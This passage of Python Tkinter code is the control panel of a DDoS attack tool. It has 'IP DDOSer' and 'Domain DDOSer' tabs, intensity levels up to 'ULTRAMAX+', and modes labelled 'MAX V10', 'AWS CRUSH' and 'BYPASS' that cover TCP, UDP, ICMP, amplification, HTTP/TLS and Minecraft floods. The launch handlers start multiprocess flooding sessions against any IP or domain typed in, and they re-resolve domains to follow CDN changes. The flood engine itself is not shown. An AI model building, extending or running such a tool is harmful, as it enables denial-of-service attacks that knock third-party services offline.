        tk.Label(mhdr,text="ATTACK VECTOR — select then hit LAUNCH",bg=BG3,fg=ORANGE_HI,font=self.fsc).pack(side="left")
        self._mdesc=tk.Label(mhdr,text="",bg=BG3,fg=CYAN,font=self.fl,anchor="e"); self._mdesc.pack(side="right",padx=8)
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        outer=tk.Frame(p,bg=BG); outer.pack(fill="both",expand=False)
        mc=tk.Canvas(outer,bg=BG,bd=0,highlightthickness=0,height=220)
        msb=tk.Scrollbar(outer,orient="vertical",command=mc.yview,bg=BG3,troughcolor=BG2,width=6)
        mc.configure(yscrollcommand=msb.set); msb.pack(side="right",fill="y"); mc.pack(side="left",fill="both",expand=True)
        rf=tk.Frame(mc,bg=BG); mw=mc.create_window((0,0),window=rf,anchor="nw")
        def _cfg(e): mc.configure(scrollregion=mc.bbox("all")); mc.itemconfig(mw,width=mc.winfo_width())
        rf.bind("<Configure>",_cfg); mc.bind("<Configure>",lambda e:mc.itemconfig(mw,width=e.width))

        self._mode_var=tk.StringVar(value="both")
        self._mode_btns={}

        def _section(title,modes,color):
            sh=tk.Frame(rf,bg=BG); sh.pack(fill="x",padx=8,pady=(4,0))
            tk.Frame(sh,bg=color,width=3).pack(side="left",fill="y")
            tk.Label(sh,text=f"  {title}",bg=BG,fg=color,font=self.ftag,anchor="w").pack(side="left",fill="x")
            row_f=tk.Frame(rf,bg=BG); row_f.pack(fill="x",padx=8)
            for i,m in enumerate(modes):
                mc2=_MODE_COLORS.get(m,WHITE)
                b=tk.Radiobutton(row_f,text=m.upper(),variable=self._mode_var,value=m,
                                 bg=BG4,fg=GREY_HI,selectcolor=BG4,activebackground=BG4,activeforeground=mc2,
                                 indicatoron=False,relief="flat",bd=1,padx=4,pady=4,font=self.ftag,width=10,
                                 highlightthickness=1,highlightcolor=mc2,highlightbackground=BORDER,
                                 cursor="hand2",command=lambda mv=m:self._on_mode(mv))
                b.grid(row=i//8,column=i%8,padx=1,pady=1,sticky="ew")
                self._mode_btns[m]=(b,mc2)
            tk.Frame(rf,bg=BORDER_HI,height=1).pack(fill="x",padx=8,pady=2)

        _section("TCP",_TCP_MODES,RED_BRIGHT); _section("UDP",_UDP_MODES,BLUE)
        _section("ICMP",_ICMP_MODES,CYAN); _section("AMP",_AMP_MODES,YELLOW)
        _section("L7/TLS/H2",_L7_MODES,PURPLE); _section("MINECRAFT v2",_MC_MODES,MC_GREEN)
        _section("COMBO/APEX",_COMBO_MODES,AMBER)

        bf=tk.Frame(p,bg=BG,pady=8,padx=16); bf.pack(fill="x")
        bkw=dict(font=self.fb,relief="flat",bd=0,cursor="hand2")
        self.sst=tk.Label(bf,text="IDLE",bg=BG,fg=GREY_HI,font=self.ft2); self.sst.pack(side="right",padx=16)
        # call AFTER sst exists
        self._on_mode("both")

        # stat row
        sf=tk.Frame(p,bg=BG2,pady=5,padx=18); sf.pack(fill="x")
        def sl(t): tk.Label(sf,text=t,bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left",padx=(0,2))
        def sv(key):
            lbl2=tk.Label(sf,text="—",bg=BG2,fg=WHITE,font=self.fm,width=12,anchor="w")
            lbl2.pack(side="left",padx=(0,16)); return lbl2
        sl("SENT"); self.ss=sv("sent")
        sl("DROPS"); self.sd=sv("drops")
        sl("PPS"); self.sp2=sv("pps")
        sl("Mbps"); self.sm=sv("mbps")
        sl("ELAPSED"); self.se=sv("el")
        sl("AVG LAT"); self.slat=sv("lat")
        sl("BOTS"); self.sbots=sv("bots")

        bf2=tk.Frame(p,bg=BG,pady=8,padx=16); bf2.pack(fill="x")
        def _mbtn(txt,col,acol,cmd,wid=18):
            return tk.Button(bf2,text=txt,bg=col,fg=BG if col not in(BG3,RED_DIM,"#3a1500") else WHITE,
                             activebackground=acol,activeforeground=BG,
                             font=self.fb,relief="flat",bd=0,padx=12,pady=10,cursor="hand2",
                             width=wid,command=cmd)

        self.bmx=_mbtn("☠ MAX V10",RED,RED_BRIGHT,self._launch_max_v10,14)
        self.bmx.pack(side="left",padx=(0,4))
        _mbtn("⚡ LAUNCH",ORANGE,ORANGE_HI,self._launch_mp,12).pack(side="left",padx=(0,4))
        _mbtn("⚙ ADAPTIVE",CYAN,WHITE,self._launch_adaptive,12).pack(side="left",padx=(0,4))
        _mbtn("💥 AWS CRUSH",NUKE_COL,RED_BRIGHT,self._launch_aws_crush,12).pack(side="left",padx=(0,4))
        _mbtn("🛡 BYPASS",PINK,WHITE,self._launch_bypass,10).pack(side="left",padx=(0,4))
        self.bsp=_mbtn("■ STOP","#3a1500",RED,self._stop_,8)
        self.bsp.config(fg="#888",state="disabled"); self.bsp.pack(side="left",padx=(0,4))
        self._mp_btns=[self.bmx]+[w for w in bf2.winfo_children() if w is not self.bsp]
        self._pulse()

    # ── INTENSITY tab ─────────────────────────────────────────────────────────
    def _build_intensity_tab(self):
        p=self.tab_int
        hdr=tk.Frame(p,bg=BG2,pady=8,padx=18); hdr.pack(fill="x")
        tk.Label(hdr,text="INTENSITY MODES (Thread Engine — Windows safe)",bg=BG2,fg=ORANGE,font=self.fsc).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        cfg=tk.Frame(p,bg=BG2,pady=8,padx=18); cfg.pack(fill="x")
        tk.Label(cfg,text="TARGET IP",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vip_int=tk.StringVar(value="")
        tk.Entry(cfg,textvariable=self.vip_int,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=22).pack(side="left",padx=(6,16),ipady=3)
        tk.Label(cfg,text="PORT",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vpo_int=tk.StringVar(value="80")
        tk.Entry(cfg,textvariable=self.vpo_int,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=6).pack(side="left",padx=(6,0),ipady=3)
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        center=tk.Frame(p,bg=BG); center.pack(expand=True,fill="both")
        inner=tk.Frame(center,bg=BG2,pady=20,padx=30)
        inner.place(relx=0.5,rely=0.4,anchor="center")
        self._int_status=tk.Label(inner,text="SELECT INTENSITY",bg=BG2,fg=GREY_HI,font=self.ft2)
        self._int_status.pack(pady=(0,16))
        grid=tk.Frame(inner,bg=BG2); grid.pack()
        modes=[("LOW",MODE_COL,"low"),("MEDIUM",YELLOW,"medium"),("HIGH",ORANGE,"high"),
               ("MAX",RED_BRIGHT,"max"),("ULTRAMAX",ULTRA_COL,"ultramax"),("ULTRAMAX+",ULTRAPLUS_COL,"ultramax_plus")]
        self._int_btns=[]
        for i,(txt,col,key) in enumerate(modes):
            b=tk.Button(grid,text=f"⚡ {txt}",bg=BG3,fg=col,
                        font=tkfont.Font(family="Consolas",size=12,weight="bold"),
                        relief="flat",bd=0,padx=28,pady=18,cursor="hand2",
                        activebackground=col,activeforeground=BG,
                        command=lambda k=key:self._launch_intensity(k))
            b.grid(row=i//3,column=i%3,padx=6,pady=6,sticky="ew")
            self._int_btns.append(b)
        self.bsp_int=tk.Button(inner,text="■ STOP",bg="#3a1500",fg="#888",
                               font=self.fb,relief="flat",bd=0,padx=16,pady=8,cursor="hand2",
                               activebackground=RED,activeforeground=WHITE,
                               command=self._stop_,state="disabled")
        self.bsp_int.pack(pady=(12,0))

    # ── DOMAIN DDOSer tab ─────────────────────────────────────────────────────
    def _build_domain_tab(self):
        p=self.tab_dom
        hdr=tk.Frame(p,bg=BG2,pady=8,padx=18); hdr.pack(fill="x")
        tk.Label(hdr,text="Domain DDOSer",bg=BG2,fg=ORANGE,font=self.fs2).pack(side="left")
        tk.Label(hdr,text="  —  resolves domain → IP, re-resolves every 10s, follows CDN rotation",
                 bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        center=tk.Frame(p,bg=BG); center.pack(expand=True,fill="both")
        inner=tk.Frame(center,bg=BG2,pady=24,padx=36)
        inner.place(relx=0.5,rely=0.4,anchor="center")
        tk.Label(inner,text="DOMAIN (or IP)",bg=BG2,fg=GREY_HI,font=self.fl).pack(anchor="w")
        self.vdom=tk.StringVar(value="")
        tk.Entry(inner,textvariable=self.vdom,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=36).pack(fill="x",ipady=6,pady=(2,12))
        row=tk.Frame(inner,bg=BG2); row.pack(fill="x")
        for lbl,var,w,def_ in [("PORT",None,8,"80"),("PROCS",None,5,str(max(2,(os.cpu_count()or 4)//2))),
                                 ("THREADS/P",None,5,"8")]:
            tk.Label(row,text=lbl,bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
            sv=tk.StringVar(value=def_)
            setattr(self,{"PORT":"vdpo","PROCS":"vdproc","THREADS/P":"vdthr"}[lbl],sv)
            tk.Entry(row,textvariable=sv,bg=BG3,fg=WHITE,insertbackground=WHITE,
                     relief="flat",bd=0,font=self.fm2,width=w).pack(side="left",padx=(4,14),ipady=4)
        tk.Label(row,text="MODE",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vdmode=tk.StringVar(value="both")
        ttk.Combobox(row,textvariable=self.vdmode,
                     values=["both","syn","udp","http","tls","bypass","aws_crush","max_v10"],
                     state="readonly",width=12,font=self.fm2).pack(side="left",padx=(4,0))

        self._dom_ip_lbl=tk.Label(inner,text="Resolved IP: —",bg=BG2,fg=CYAN,font=self.fm)
        self._dom_ip_lbl.pack(pady=(12,4),anchor="w")
        self._dom_status=tk.Label(inner,text="IDLE",bg=BG2,fg=GREY_HI,font=self.fl,justify="left")
        self._dom_status.pack(anchor="w")

        self.b_dom=tk.Button(inner,text="🌐  DOMAIN FLOOD",bg=BLUE,fg=WHITE,
                             font=tkfont.Font(family="Consolas",size=14,weight="bold"),
                             relief="flat",bd=0,padx=30,pady=14,
                             activebackground=CYAN,activeforeground=BG,
                             cursor="hand2",command=self._launch_domain)
        self.b_dom.pack(fill="x",pady=(16,8))
        self.b_dom_stop=tk.Button(inner,text="■  STOP",bg="#3a1500",fg="#888",
                                  font=self.fb,relief="flat",bd=0,padx=20,pady=8,
                                  activebackground=RED,activeforeground=WHITE,
                                  cursor="hand2",command=self._stop_,state="disabled")
        self.b_dom_stop.pack(fill="x")

    # ── ELSE OPTIONS tab ──────────────────────────────────────────────────────
    def _build_else_tab(self):
        p=self.tab_else
        cfg=tk.Frame(p,bg=BG2,pady=8,padx=16); cfg.pack(fill="x")
        tk.Label(cfg,text="ELSE OPTIONS — ALL MODES (MP ENGINE)",bg=BG2,fg=ORANGE,font=self.fs2).pack(side="left",padx=(0,20))
        def ef(label,var,w=10):
            f=tk.Frame(cfg,bg=BG2); f.pack(side="left",padx=6)
            tk.Label(f,text=label,bg=BG2,fg=GREY_HI,font=self.fl).pack(anchor="w")
            tk.Entry(f,textvariable=var,bg=BG3,fg=WHITE,insertbackground=WHITE,
                     relief="flat",bd=0,font=self.fm2,width=w).pack(ipady=3)
        self.ve_ip    =tk.StringVar(value=""); ef("TARGET IP/DOMAIN",self.ve_ip,20)
        self.ve_port  =tk.StringVar(value="80"); ef("PORT",self.ve_port,6)
        self.ve_proc  =tk.StringVar(value=str(max(2,(os.cpu_count()or 4)//2))); ef("PROCS",self.ve_proc,5)
        self.ve_thr   =tk.StringVar(value="8"); ef("THREADS/P",self.ve_thr,5)
        self.ve_psz   =tk.StringVar(value="1400"); ef("PAYLOAD",self.ve_psz,6)
        self.ve_mchold=tk.StringVar(value="500"); ef("MC HOLD ms",self.ve_mchold,6)
        self.ve_mcconns=tk.StringVar(value="200"); ef("MC CONNS",self.ve_mcconns,6)

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        self._edesc=tk.Label(p,text="",bg=BG3,fg=CYAN,font=self.fm,
                             wraplength=900,justify="left",anchor="w",padx=14,pady=5)
        self._edesc.pack(fill="x")
        tk.Frame(p,bg=BORDER_HI,height=1).pack(fill="x")

        outer=tk.Frame(p,bg=BG); outer.pack(fill="both",expand=True)
        mc=tk.Canvas(outer,bg=BG,bd=0,highlightthickness=0)
        msb=tk.Scrollbar(outer,orient="vertical",command=mc.yview,bg=BG3,troughcolor=BG2,width=8)
        mc.configure(yscrollcommand=msb.set); msb.pack(side="right",fill="y"); mc.pack(side="left",fill="both",expand=True)
        rf=tk.Frame(mc,bg=BG); mw=mc.create_window((0,0),window=rf,anchor="nw")
        def _cfg(e): mc.configure(scrollregion=mc.bbox("all")); mc.itemconfig(mw,width=mc.winfo_width())
        rf.bind("<Configure>",_cfg); mc.bind("<Configure>",lambda e:mc.itemconfig(mw,width=e.width))

        self._else_mode_var=tk.StringVar(value="both"); self._else_mode_btns={}

        def section(title,modes,color):
            sh=tk.Frame(rf,bg=BG); sh.pack(fill="x",padx=8,pady=(4,0))
            tk.Frame(sh,bg=color,width=3).pack(side="left",fill="y")
            tk.Label(sh,text=f"  {title}",bg=BG,fg=color,font=self.ftag,anchor="w").pack(side="left",fill="x")
            row_f=tk.Frame(rf,bg=BG); row_f.pack(fill="x",padx=8)
            for i,m in enumerate(modes):
                mc2=_MODE_COLORS.get(m,WHITE)
                b=tk.Radiobutton(row_f,text=m.upper(),variable=self._else_mode_var,value=m,
                                 bg=BG4,fg=GREY_HI,selectcolor=BG4,activebackground=BG4,activeforeground=mc2,
                                 indicatoron=False,relief="flat",bd=1,padx=4,pady=4,font=self.ftag,width=10,
                                 highlightthickness=1,highlightcolor=mc2,highlightbackground=BORDER,
                                 cursor="hand2",command=lambda mv=m:self._on_else_mode(mv))
                b.grid(row=i//8,column=i%8,padx=1,pady=1,sticky="ew")
                self._else_mode_btns[m]=(b,mc2)
            tk.Frame(rf,bg=BORDER_HI,height=1).pack(fill="x",padx=8,pady=2)

        section("TCP",_TCP_MODES,RED_BRIGHT); section("UDP",_UDP_MODES,BLUE)
        section("ICMP",_ICMP_MODES,CYAN); section("AMP",_AMP_MODES,YELLOW)
        section("L7/TLS/H2",_L7_MODES,PURPLE); section("MINECRAFT v2",_MC_MODES,MC_GREEN)
        section("COMBO/APEX",_COMBO_MODES,AMBER)

        ebf=tk.Frame(p,bg=BG,pady=8,padx=16); ebf.pack(fill="x")
        bkw=dict(font=self.fb,relief="flat",bd=0,padx=16,pady=10,cursor="hand2")
        self.be_launch=tk.Button(ebf,text="⚡ LAUNCH (MP ENGINE)",bg=AMBER,fg=BG,
                                 activebackground=YELLOW,activeforeground=BG,
                                 command=self._launch_else,**bkw)
        self.be_launch.pack(side="left",padx=(0,8))
        self.be_stop=tk.Button(ebf,text="■ STOP",bg="#3a1500",fg="#888",
                               activebackground=RED,activeforeground=WHITE,
                               command=self._stop_,state="disabled",**bkw)
        self.be_stop.pack(side="left",padx=(0,8))
        self._else_status=tk.Label(ebf,text="IDLE — select mode above",bg=BG,fg=GREY_HI,font=self.ft2)
        self._else_status.pack(side="left",padx=12)
        self._else_bots_lbl=tk.Label(ebf,text="PROCS: 0",bg=BG,fg=GREEN_BRIGHT,font=self.ft2)
        self._else_bots_lbl.pack(side="right",padx=12)
        # call AFTER _else_status and _else_bots_lbl exist
        self._on_else_mode("both")

    # ── IP DDOSer tab ─────────────────────────────────────────────────────────
    def _build_ip_tab(self):
        p=self.tab_ip
        hdr=tk.Frame(p,bg=BG2,pady=12,padx=24); hdr.pack(fill="x")
        tk.Label(hdr,text="IP DDOSer",bg=BG2,fg=ORANGE,font=self.fs2).pack(side="left")
        tk.Label(hdr,text="  —  drop in an IP and fire MAX V10 instantly",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        center=tk.Frame(p,bg=BG); center.pack(expand=True,fill="both")
        inner=tk.Frame(center,bg=BG2,pady=30,padx=40); inner.place(relx=0.5,rely=0.4,anchor="center")
        tk.Label(inner,text="TARGET IP  (IPv4 or IPv6)",bg=BG2,fg=GREY_HI,font=self.fl).pack(anchor="w")
        self.vip_ddos=tk.StringVar(value="")
        tk.Entry(inner,textvariable=self.vip_ddos,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=36).pack(fill="x",ipady=6,pady=(2,12))
        row=tk.Frame(inner,bg=BG2); row.pack(fill="x")
        tk.Label(row,text="PORT",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vpo_ddos=tk.StringVar(value="80")
        tk.Entry(row,textvariable=self.vpo_ddos,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=8).pack(side="left",padx=(6,20),ipady=4)
        tk.Label(row,text="PROCESSES",bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vproc_ddos=tk.StringVar(value=str(os.cpu_count() or 4))
        tk.Entry(row,textvariable=self.vproc_ddos,bg=BG3,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=6).pack(side="left",padx=(6,20),ipady=4)
        self.b_ddos=tk.Button(inner,text="💀  DDOS IP  (MAX V10)",bg=RED,fg=WHITE,
                              font=tkfont.Font(family="Consolas",size=14,weight="bold"),
                              relief="flat",bd=0,padx=30,pady=14,
                              activebackground=RED_BRIGHT,activeforeground=WHITE,
                              cursor="hand2",command=self._launch_ip_ddos)
        self.b_ddos.pack(fill="x",pady=(20,8))
        self.b_ddos_stop=tk.Button(inner,text="■  STOP",bg="#3a1500",fg="#888",
                                   font=self.fb,relief="flat",bd=0,padx=20,pady=8,
                                   activebackground=RED,activeforeground=WHITE,
                                   cursor="hand2",command=self._stop_,state="disabled")
        self.b_ddos_stop.pack(fill="x",pady=(0,4))
        self._ddos_status=tk.Label(inner,text="IDLE",bg=BG2,fg=YELLOW,font=self.ft2)
        self._ddos_status.pack()
        tk.Label(inner,text="uses MAX V10 — all 40+ vectors, multiprocessing, CPU peg, RAM bomb",
                 bg=BG2,fg=GREY_HI,font=self.fl).pack(pady=(8,0))

    # ── mode helpers ──────────────────────────────────────────────────────────
    def _on_mode(self,m):
        self._sel_mode=m; col=_MODE_COLORS.get(m,WHITE); desc=_MODE_DESC.get(m,"")
        self._mdesc.config(text=f"  ▸  {desc}",fg=col)
        try: self.sst.config(text=m.upper(),fg=col)
        except: pass
        for k,(b,c) in self._mode_btns.items():
            if k==m: b.config(fg=BG,bg=c,highlightbackground=c)
            else:    b.config(fg=GREY_HI,bg=BG4,highlightbackground=BORDER)

    def _on_else_mode(self,m):
        self._else_mode=m; self._else_mode_var.set(m)
        col=_MODE_COLORS.get(m,WHITE); desc=_MODE_DESC.get(m,"")
        self._edesc.config(text=f"  ▸  {desc}",fg=col)
        self._else_status.config(text=f"READY: {m.upper()}",fg=col)
        for k,(b,c) in self._else_mode_btns.items():
            if k==m: b.config(fg=BG,bg=c,highlightbackground=c)
            else:    b.config(fg=GREY_HI,bg=BG4,highlightbackground=BORDER)

    # ── launch helpers ────────────────────────────────────────────────────────
    def _get_mp_params(self):
        ip=self.vip.get().strip()
        if not ip: self._ll("[!] no target IP","r2"); return None
        try:
            port=int(self.vpo.get()); n_proc=max(1,int(self.vproc.get()))
            n_thr=max(1,int(self.vthr.get())); dur=int(self.vdur.get())
            psz=max(1,min(MAX_PAYLOAD,int(self.vpsz.get())))
            self._gov_cpu=int(self.vgov.get()); ram_pct=int(self.vram.get())
            resolved=resolve_domain(ip)
            if resolved!=ip: self._ll(f"[*] resolved {ip} → {resolved}","c")
            return resolved,port,n_proc,n_thr,dur,psz,ram_pct
        except Exception as e:
            self._ll(f"[!] bad input: {e}","r2"); return None

    def _launch_mp(self):
        r=self._get_mp_params()
        if not r: return
        ip,port,n_proc,n_thr,dur,psz,ram_pct=r
        cpu_peg=self.vcpu.get(); ram_bomb=self.vramb.get(); adaptive=self.vadapt.get()
        self._fire_mp(ip,port,self._sel_mode,n_proc,n_thr,dur,psz,
                      cpu_peg,ram_bomb,ram_pct,adaptive=adaptive)

    def _launch_aws_crush(self):
        r=self._get_mp_params()
        if not r: return
        ip,port,n_proc,n_thr,dur,psz,ram_pct=r
        self._fire_mp(ip,port,"aws_crush",n_proc,n_thr,0,MAX_PAYLOAD,True,False,ram_pct)

    def _launch_bypass(self):
        r=self._get_mp_params()
        if not r: return
        ip,port,n_proc,n_thr,dur,psz,ram_pct=r
        self._fire_mp(ip,port,"bypass",n_proc,n_thr,0,MAX_PAYLOAD,False,False,ram_pct)

    def _launch_max_v10(self):
        r=self._get_mp_params()
        if not r: return
        ip,port,n_proc,n_thr,_,_,_=r
        cores=os.cpu_count() or 4
        self._fire_mp(ip,port,"max_v10",max(n_proc,cores),max(n_thr,16),0,MAX_PAYLOAD,
                      True,True,100,max_mode=True)

    def _launch_adaptive(self):
        r=self._get_mp_params()
        if not r: return
        ip,port,n_proc,n_thr,dur,psz,ram_pct=r
        self._fire_mp(ip,port,self._sel_mode,n_proc,n_thr,dur,psz,
                      self.vcpu.get(),self.vramb.get(),ram_pct,adaptive=True)

    def _fire_mp(self,ip,port,mode,n_proc,n_thr,dur,psz,
                 cpu_peg,ram_bomb,ram_pct,max_mode=False,adaptive=False):
        if self.running: return
        self.running=True; self._t0=time.monotonic()
        self._set_mp_running(True)
        col=NUKE_COL if max_mode else _MODE_COLORS.get(mode,CYAN)
        suffix=" ☠MAX" if max_mode else(" ⚙GOV" if adaptive else"")
        self.sst.config(text=mode.upper()+suffix,fg=col)
        self._ll(f"[*] MP→ {ip}:{port} | {mode.upper()}{suffix} | {n_proc}P×{n_thr}T | {dur or '∞'}s",col)
        if adaptive: self._gov_bar.config(text=f"GOV: ON {self._gov_cpu}%",fg=CYAN)
        def on_tick(el,sent,byt,drop,pps,mbps,avg_lat,_a,_b,_c,bots=0):
            self.root.after(0,lambda:self._upd(el,sent,drop,pps,mbps,avg_lat,bots))
        threading.Thread(target=run_mp_session,
            args=(ip,port,mode,n_proc,n_thr,dur,psz,0,500,200,
                  cpu_peg,ram_bomb,ram_pct,on_tick,self._done_mp,lambda*a:None),
            kwargs={"max_mode":max_mode,"adaptive":adaptive},daemon=True).start()

    def _launch_intensity(self,mode_key):
        if self.running: return
        ip=self.vip_int.get().strip() or self.vip.get().strip()
        if not ip: self._ll("[!] no IP","r2"); return
        try: port=int(self.vpo_int.get()); ipaddress.ip_address(ip.split("%",1)[0])
        except Exception as e: self._ll(f"[!] {e}","r2"); return
        self.running=True; self._t0=time.monotonic()
        self._set_intensity_running(True)
        self._int_status.config(text=mode_key.upper().replace("_"," "),fg=ULTRA_COL)
        def on_tick(el,sent,byt,drop,pps,mbps,avg_lat,_a,_b,_c,bots=0):
            self.root.after(0,lambda:self._upd(el,sent,drop,pps,mbps,avg_lat,bots))
        threading.Thread(target=run_thr_session,
            args=(ip,port,256,MAX_PAYLOAD,MAX_DURATION,0,0,mode_key,
                  on_tick,self._done_int,lambda*a:None),daemon=True).start()

    def _launch_domain(self):
        if self.running: return
        domain=self.vdom.get().strip()
        if not domain: self._ll("[!] no domain","r2"); return
        try:
            port=int(self.vdpo.get()); n_proc=max(1,int(self.vdproc.get()))
            n_thr=max(1,int(self.vdthr.get())); mode=self.vdmode.get()
        except Exception as e: self._ll(f"[!] {e}","r2"); return
        try: ip=socket.gethostbyname(domain)
        except Exception as e: self._ll(f"[!] resolve failed: {e}","r2"); return
        self._dom_ip_lbl.config(text=f"Resolved IP: {ip}",fg=GREEN_BRIGHT)
        self._dom_status.config(text=f"FIRING → {domain} ({ip}):{port} | {mode.upper()}",fg=ORANGE)
        self.running=True; self._t0=time.monotonic()
        self.b_dom.config(state="disabled"); self.b_dom_stop.config(state="normal",bg=RED,fg=WHITE)
        self._ll(f"[*] DOMAIN DDOSer → {domain} ({ip}):{port} | {mode.upper()} | {n_proc}P×{n_thr}T",BLUE)
        self._ll(f"[*] Domain watcher armed — re-resolves every 10s",CYAN)

        def on_ip_change(new_ip):
            self._dom_ip_lbl.config(text=f"Resolved IP: {new_ip}  ← CHANGED",fg=ORANGE_HI)
            self.root.after(0,lambda:self._dom_status.config(text=f"IP CHANGED → now targeting {new_ip}",fg=ORANGE_HI))

        watcher=DomainTracker(domain,port=port,interval=5.0,on_change=on_ip_change)  # v12: live re-resolution

        def on_tick(el,sent,byt,drop,pps,mbps,avg_lat,_a,_b,_c,bots=0):
            self.root.after(0,lambda:self._upd(el,sent,drop,pps,mbps,avg_lat,bots))

        def on_done():
            watcher.stop()
            self.root.after(0,self._done_domain)

        threading.Thread(target=run_mp_session,
            args=(ip,port,mode,n_proc,n_thr,0,MAX_PAYLOAD,0,500,200,
                  False,False,99,on_tick,on_done,lambda*a:None),daemon=True).start()

    def _launch_else(self):
        if self.running: return
        ip=self.ve_ip.get().strip() or self.vip.get().strip()
        if not ip: self._ll("[!] no IP","r2"); return
        try:
            port=int(self.ve_port.get()); n_proc=max(1,int(self.ve_proc.get()))
            n_thr=max(1,int(self.ve_thr.get())); psz=max(1,min(MAX_PAYLOAD,int(self.ve_psz.get())))
            mc_hold=int(self.ve_mchold.get()); mc_conns=int(self.ve_mcconns.get())
            resolved=resolve_domain(ip)
            if resolved!=ip: self._ll(f"[*] resolved {ip} → {resolved}","c")
        except Exception as e: self._ll(f"[!] {e}","r2"); return
        self.running=True; self._t0=time.monotonic()
        self._set_else_running(True)
        mode=self._else_mode; col=_MODE_COLORS.get(mode,AMBER)
        self._else_status.config(text=f"RUNNING: {mode.upper()} (MP)",fg=col)
        self._ll(f"[*] ELSE MP → {resolved}:{port} | {mode.upper()} | {n_proc}P×{n_thr}T | {psz}B",col)
        def on_tick(el,sent,byt,drop,pps,mbps,avg_lat,_a,_b,_c,bots=0):
            self.root.after(0,lambda:(self._else_bots_lbl.config(text=f"PROCS: {bots}"),
                                      self._upd(el,sent,drop,pps,mbps,avg_lat,bots)))
        threading.Thread(target=run_mp_session,
            args=(resolved,port,mode,n_proc,n_thr,0,psz,0,mc_hold,mc_conns,
                  False,False,99,on_tick,self._done_else,lambda*a:None),daemon=True).start()

    def _launch_ip_ddos(self):
        if self.running: return
        ip=self.vip_ddos.get().strip()
        try:
            port=int(self.vpo_ddos.get()); n_proc=max(1,int(self.vproc_ddos.get()))
            ipaddress.ip_address(ip.split("%",1)[0])
        except Exception as e: self._ll(f"[!] {e}","r2"); return
        self.running=True; self._t0=time.monotonic()
        self.b_ddos.config(state="disabled")
        self.b_ddos_stop.config(state="normal",bg=RED,fg=WHITE)
        self._ddos_status.config(text="FIRING MAX V10...",fg=RED_BRIGHT)
        self._ll(f"[*] IP DDOSer MAX V10 → {ip}:{port} | {n_proc} procs | ALL VECTORS | CPU+RAM",NUKE_COL)
        def on_tick(el,sent,byt,drop,pps,mbps,avg_lat,_a,_b,_c,bots=0):
            self.root.after(0,lambda:self._upd(el,sent,drop,pps,mbps,avg_lat,bots))
        threading.Thread(target=run_mp_session,
            args=(ip,port,"max_v10",n_proc,16,0,MAX_PAYLOAD,0,500,200,
                  True,True,100,on_tick,self._done_ip,lambda*a:None),
            kwargs={"max_mode":True},daemon=True).start()

    def _stop_(self): _request_stop()

    # ── update/done ───────────────────────────────────────────────────────────
    def _upd(self,el,sent,drop,pps,mbps,avg_lat,bots):
        self.ss.config(text=f"{sent:,}"); self.sd.config(text=f"{drop:,}")
        self.sp2.config(text=f"{pps:,.0f}"); self.sm.config(text=f"{mbps:.3f}")
        self.se.config(text=f"{el:.1f}s"); self.slat.config(text=f"{avg_lat:.1f}ms" if avg_lat>0 else "—")
        self.sbots.config(text=str(bots)); self._bots_bar.config(text=f"BOTS/PROCS: {bots}")

    def _done_mp(self):    self.root.after(0,self._fin_mp)
    def _done_int(self):   self.root.after(0,self._fin_int)
    def _done_domain(self):self.root.after(0,self._fin_domain)
    def _done_else(self):  self.root.after(0,self._fin_else)
    def _done_ip(self):    self.root.after(0,self._fin_ip)

    def _fin_mp(self):
        self.running=False; self._set_mp_running(False)
        self.sst.config(text="DONE",fg=YELLOW); self._gov_bar.config(text="GOV: OFF",fg=GREY_HI)
        self._pulse()
    def _fin_int(self):
        self.running=False; self._set_intensity_running(False)
        self._int_status.config(text="DONE",fg=YELLOW)
    def _fin_domain(self):
        self.running=False
        self.b_dom.config(state="normal")
        self.b_dom_stop.config(state="disabled",bg="#3a1500",fg="#888")
        self._dom_status.config(text="DONE",fg=YELLOW)
    def _fin_else(self):
        self.running=False; self._set_else_running(False)
        self._else_status.config(text="DONE",fg=YELLOW)
        self._else_bots_lbl.config(text="PROCS: 0")
    def _fin_ip(self):
        self.running=False
        self.b_ddos.config(state="normal")
        self.b_ddos_stop.config(state="disabled",bg="#3a1500",fg="#888")
        self._ddos_status.config(text="DONE",fg=YELLOW)

    def _set_mp_running(self,v):
        en="disabled" if v else "normal"
        for b in self._mp_btns:
            try: b.config(state=en)
            except: pass
        self.bsp.config(state="normal" if v else "disabled",
                        bg=RED if v else "#3a1500",fg=WHITE if v else "#888")
    def _set_intensity_running(self,v):
        en="disabled" if v else "normal"
        for b in self._int_btns:
            try: b.config(state=en)
            except: pass
        self.bsp_int.config(state="normal" if v else "disabled",
                            bg=RED if v else "#3a1500",fg=WHITE if v else "#888")
    def _set_else_running(self,v):
        self.be_launch.config(state="disabled" if v else "normal")
        self.be_stop.config(state="normal" if v else "disabled",
                            bg=RED if v else "#3a1500",fg=WHITE if v else "#888")

    def _pulse(self):
        if self.running: return
        self._pulse_p=not self._pulse_p
        try:
            col=ORANGE if self._pulse_p else ORANGE_DIM
            self.bmx.config(bg=col if self._pulse_p else RED_DIM,
                            fg=WHITE if self._pulse_p else "#ff4444")
        except: pass
        self.root.after(700,self._pulse)

    def _clr(self):
        self.log.config(state="normal"); self.log.delete("1.0","end"); self.log.config(state="disabled")

